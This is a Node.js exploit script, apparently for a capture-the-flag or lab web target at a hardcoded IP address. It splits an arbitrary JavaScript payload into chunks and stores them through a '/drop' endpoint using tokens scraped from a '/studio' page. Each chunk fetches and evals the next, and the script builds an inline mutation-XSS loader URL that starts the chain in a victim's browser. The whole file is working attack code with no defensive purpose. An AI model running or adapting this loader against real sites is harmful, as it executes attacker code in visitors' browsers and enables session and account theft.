// Deploy a JS payload through /drop chunk chaining and build an inline mXSS loader.
// usage: node deploy.js <codefile> [base]
const fs = require('fs');
const { buildInline } = require('./inline.js');
const BASE = process.argv[3] || 'http://136.71.2.216:6012';
const CHUNK = 3000;

async function mintToken() {
  const r = await fetch(BASE + '/studio');
  const html = await r.text();
  const m = html.match(/id="team"[^>]*value="([^"]*)"/);
  if (!m) throw new Error('no token');
  return m[1];
}
async function dropWrite(tok, body) {
  const r = await fetch(BASE + '/drop?t=' + encodeURIComponent(tok), { method: 'POST', body });
  if (!r.ok) throw new Error('drop write ' + r.status);
  return await r.text();
}

(async () => {
  const file = process.argv[2];
  let code = fs.readFileSync(file, 'utf8');
  const parts = [];
  for (let i = 0; i < code.length; i += CHUNK) parts.push(code.slice(i, i + CHUNK));
  const tokens = [];
  for (let i = 0; i < parts.length; i++) tokens.push(await mintToken());
  for (let i = 0; i < parts.length; i++) {
    let chunk = 'window.__SRC__=(window.__SRC__||"")+' + JSON.stringify(parts[i]) + ';';
    if (i + 1 < parts.length) chunk += 'fetch("/drop?t=' + tokens[i + 1] + '").then(function(r){return r.text()}).then(eval);';
    else chunk += 'eval(window.__SRC__);';
    await dropWrite(tokens[i], chunk);
  }
  const inline = buildInline('fetch("/drop?t=' + tokens[0] + '").then(function(r){return r.text()}).then(eval)');
  const url = BASE + '/studio?team=deploy&html=' + encodeURIComponent(inline);
  fs.writeFileSync('/tmp/deploy_inline_url.txt', url);
  fs.writeFileSync('/tmp/deploy_tokens.json', JSON.stringify(tokens));
  console.log('parts', parts.length, 'tokens', tokens.join(','), 'inline url len', url.length);
})().catch((e) => { console.error(e); process.exit(1); });
